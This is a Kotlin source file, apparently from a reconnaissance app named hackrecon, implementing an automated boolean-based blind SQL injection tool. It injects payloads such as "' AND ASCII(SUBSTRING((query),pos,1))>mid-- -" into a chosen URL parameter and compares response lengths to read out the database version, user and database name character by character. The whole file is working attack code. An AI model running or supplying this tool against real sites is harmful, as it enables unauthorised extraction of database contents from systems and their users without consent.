package com.hackrecon.app

object BlindSqli {
    private var falseLen: Int? = null

    fun dump(target: String, param: String, baseValue: String): String {
        val out = StringBuilder()
        val fr = runCatching { Http.get(setParam(target, param, "$baseValue' AND 1=2-- -")) }.getOrNull()
        falseLen = fr?.body?.length ?: 0
        for ((q, label) in listOf("version()" to "Version", "user()" to "User", "database()" to "Database")) {
            val v = runCatching { extract(target, param, baseValue, q, 40) }.getOrNull() ?: ""
            out.appendLine("$label: $v")
        }
        return out.toString()
    }

    private fun extract(target: String, param: String, baseValue: String, query: String, length: Int): String {
        val sb = StringBuilder()
        for (pos in 1..length) {
            val c = extractChar(target, param, baseValue, query, pos) ?: break
            if (c == '\u0000') break
            sb.append(c)
        }
        return sb.toString().trim()
    }

    private fun extractChar(target: String, param: String, baseValue: String, query: String, pos: Int): Char? {
        var lo = 32; var hi = 126
        while (lo < hi) {
            val mid = (lo + hi) / 2
            val r = runCatching {
                Http.get(setParam(target, param, "$baseValue' AND ASCII(SUBSTRING(($query),$pos,1))>$mid-- -"))
            }.getOrNull() ?: return null
            if (isTrue(r)) lo = mid + 1 else hi = mid
        }
        val r = runCatching {
            Http.get(setParam(target, param, "$baseValue' AND ASCII(SUBSTRING(($query),$pos,1))=$lo-- -"))
        }.getOrNull() ?: return null
        return if (isTrue(r)) lo.toChar() else null
    }

    private fun isTrue(r: Resp): Boolean = r.body.length > (falseLen ?: 0) + 10

    private fun setParam(url: String, key: String, value: String): String {
        val base = url.substringBefore('?')
        val q = url.substringAfter('?', "")
        val pairs = q.split("&").filter { it.isNotEmpty() }.map {
            val i = it.indexOf('=')
            (if (i < 0) it else it.substring(0, i)) to (if (i < 0) "" else it.substring(i + 1))
        }.toMutableList()
        var replaced = false
        for (i in pairs.indices) if (pairs[i].first == key) { pairs[i] = key to value; replaced = true }
        if (!replaced) pairs.add(key to value)
        return "$base?" + pairs.joinToString("&") { "${it.first}=${it.second}" }
    }
}
